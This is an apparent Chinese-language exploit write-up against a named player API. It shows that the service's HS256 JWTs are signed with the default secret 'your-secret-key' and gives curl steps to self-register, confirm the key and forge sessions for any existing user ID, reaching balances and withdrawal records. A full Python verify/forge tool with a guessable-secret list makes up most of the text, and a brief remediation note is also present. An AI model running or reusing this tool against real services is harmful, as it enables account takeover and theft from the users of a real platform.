# officialultrapanda 玩家 API JWT HS256 默认密钥 your-secret-key → 伪造任意已存在用户会话

目标：https://api.officialultrapanda.com（玩家端 API，/api/v1/*，`Authorization: Bearer <JWT>`）
组件：HS256 JWT 认证（NestJS 风格 JSON，用户标识为 MongoDB 24 位 hex ObjectId 存于 payload `id`）

## 1. 原理与判据

- 令牌头固定为 `{"alg":"HS256","typ":"JWT"}`，payload 形如
  `{"id":"<24位hex>","email":"...","role":"user","iat":...,"exp":...}`。
- 签名密钥是项目脚手架默认值 **`your-secret-key`**（未在部署时替换）。
- 判定三件套（缺一不可，否则结论不成立）：
  1. **字节级重算**：对真实 token 的 `header.payload` 用候选密钥做 HMAC-SHA256，base64url 后与第三段逐字节一致；
  2. **服务端接受**：用该密钥重签（原 payload 不动）的 token 打受保护接口返回 200 且业务数据与真实 token 一致；
  3. **阴性对照**：换其他候选密钥重签同一 payload → 401 `INVALID_TOKEN`，排除「服务端压根不校验签名」。

## 2. 复现步骤

### 2.0 前置：自助注册并登录，取一份真实 JWT

```bash
# 无 captcha、无手机号；mail.tm 临时邮箱可自助收码
curl -s -X POST https://api.<主域>/api/v1/auth/send-verification-code \
  -H 'Content-Type: application/json' -d '{"email":"<临时邮箱>"}'

curl -s -X POST https://api.<主域>/api/v1/auth/register \
  -H 'Content-Type: application/json' \
  -d '{"email":"<临时邮箱>","password":"<口令>","code":"<邮件验证码>","username":"<用户名>"}'

curl -s -X POST https://api.<主域>/api/v1/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"<临时邮箱>","password":"<口令>"}'
# 200 {"success":true,"data":{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...."}}
```

解 header/payload 确认 `alg=HS256`、字段名（本目标为 `id`/`email`/`role`/`iat`/`exp`）。

### 2.1 坐实密钥（离线，零请求）

```bash
python3 officialultrapanda_jwt_default_secret_forge.py verify '<样本JWT>'
# 判据：your-secret-key 的 HMAC-SHA256 与 token 第三段逐字节一致
```

### 2.2 重签原 payload，确认服务端接受

```bash
python3 officialultrapanda_jwt_default_secret_forge.py forge '<样本JWT>' --keep-payload
curl -s https://api.<主域>/api/v1/balance -H "Authorization: Bearer <重签令牌>"
```

```json
{"success":true,"message":"User balance fetched successfully","data":{"balance":1}}
```

与真实 JWT 访问结果完全一致 ⇒ 服务端认这份伪造签名。

### 2.3 换 id：伪造任意已存在用户的会话

```bash
python3 officialultrapanda_jwt_default_secret_forge.py forge '<样本JWT>' --id <目标USER_ID>
curl -s https://api.<主域>/api/v1/withdrawals/me -H "Authorization: Bearer <伪造令牌>"
curl -s https://api.<主域>/api/v1/balance        -H "Authorization: Bearer <伪造令牌>"
# 200 且返回该 id 的台账/余额 ⇒ 账号接管
```

### 2.4 阴性对照与边界

```bash
# 错误密钥重签同一 payload
python3 officialultrapanda_jwt_default_secret_forge.py forge '<样本JWT>' --secret secret --keep-payload
# → 401 {"success":false,"message":"Invalid token","error":"INVALID_TOKEN"}

# role 提权尝试
python3 officialultrapanda_jwt_default_secret_forge.py forge '<样本JWT>' --role admin
curl -s https://api.<主域>/api/v1/withdrawals/admin -H "Authorization: Bearer <令牌>"
# → 403 ADMIN_REQUIRED：admin 判定回库读角色，不认 payload 里的 role

# id 改相邻值
# → 401 USER_NOT_FOUND：服务端按 id 查库，只能伪造已存在的用户
```

## 3. 影响

- 任意已存在用户 `_id`（可来自注册接口回显、公开榜单、前端本地存储、可枚举的 24 位 hex）均可被伪造会话 ⇒ 账号接管、余额/提现台账/个人信息越权读取、以受害者身份发起提现等写操作。
- 是「提权到管理员 / 伪造员工令牌」的前置原语：一旦拿到或枚举到真实管理员 `_id`，同一密钥即可直接签出管理员会话（role 以 DB 为准，故必须用真实 admin 的 id）。
- 修复：替换为高熵随机密钥（≥32 字节）并从环境变量/密钥管理注入；轮换历史令牌；payload 中避免放权限判定，改为服务端会话/角色查询。

## 4. 脚本

见同目录 `officialultrapanda_jwt_default_secret_forge.py`（verify / forge 两个子命令，无第三方依赖，forge 用 urllib）。

```python
#!/usr/bin/env python3
"""officialultrapanda JWT HS256 默认密钥验证与伪造工具

用法:
  python3 officialultrapanda_jwt_default_secret_forge.py verify '<JWT>'
  python3 officialultrapanda_jwt_default_secret_forge.py forge '<JWT>' --keep-payload
  python3 officialultrapanda_jwt_default_secret_forge.py forge '<JWT>' --id <USER_ID>
  python3 officialultrapanda_jwt_default_secret_forge.py forge '<JWT>' --secret secret --keep-payload   # 阴性对照
依赖: 无（仅标准库）
"""
import argparse
import base64
import hashlib
import hmac
import json
import sys
import time

DEFAULT_SECRET = "your-secret-key"
CANDIDATES = [
    "your-secret-key",
    "secret",
    "jwt_secret",
    "jwt-secret",
    "supersecret",
    "your_secret_key",
    "changeme",
    "officialultrapanda",
    "ultrapanda",
]


def b64u(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def b64u_dec(seg: str) -> bytes:
    return base64.urlsafe_b64decode(seg + "=" * (-len(seg) % 4))


def sign(secret: str, signing_input: str) -> str:
    return b64u(hmac.new(secret.encode(), signing_input.encode(), hashlib.sha256).digest())


def verify(token: str) -> None:
    h, p, s = token.split(".")
    print("[*] header :", b64u_dec(h).decode())
    print("[*] payload:", b64u_dec(p).decode())
    hit = False
    for cand in CANDIDATES:
        if sign(cand, f"{h}.{p}") == s:
            print(f"[+] HIT 密钥 = {cand!r}（签名段逐字节一致）")
            hit = True
    if not hit:
        print("[-] 候选密钥均未命中（继续扩充字典或离线爆破）")
        sys.exit(1)


def forge(token: str, args) -> str:
    h, p, _ = token.split(".")
    header = json.loads(b64u_dec(h))
    payload = json.loads(b64u_dec(p))

    if not args.keep_payload:
        if args.id:
            payload["id"] = args.id
        if args.role:
            payload["role"] = args.role
        if args.exp:
            payload["exp"] = int(time.time()) + args.exp
        elif "exp" in payload:
            payload["exp"] = max(int(payload["exp"]), int(time.time()) + 3600)

    h2 = b64u(json.dumps(header, separators=(",", ":")).encode())
    p2 = b64u(json.dumps(payload, separators=(",", ":")).encode())
    out = f"{h2}.{p2}.{sign(args.secret, f'{h2}.{p2}')}"
    print(out)
    return out


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("action", choices=["verify", "forge"])
    ap.add_argument("token", help="真实样本 JWT")
    ap.add_argument("--secret", default=DEFAULT_SECRET)
    ap.add_argument("--keep-payload", action="store_true", help="完全不改 payload（最稳的对照）")
    ap.add_argument("--id", help="替换 payload.id（24 位 hex ObjectId，必须已存在）")
    ap.add_argument("--role", help="替换 payload.role（注意: admin 以 DB 角色为准，改了也会 403）")
    ap.add_argument("--exp", type=int, help="有效期秒数（从当前时间起）")
    args = ap.parse_args()

    if args.action == "verify":
        verify(args.token)
    else:
        forge(args.token, args)


if __name__ == "__main__":
    main()
```
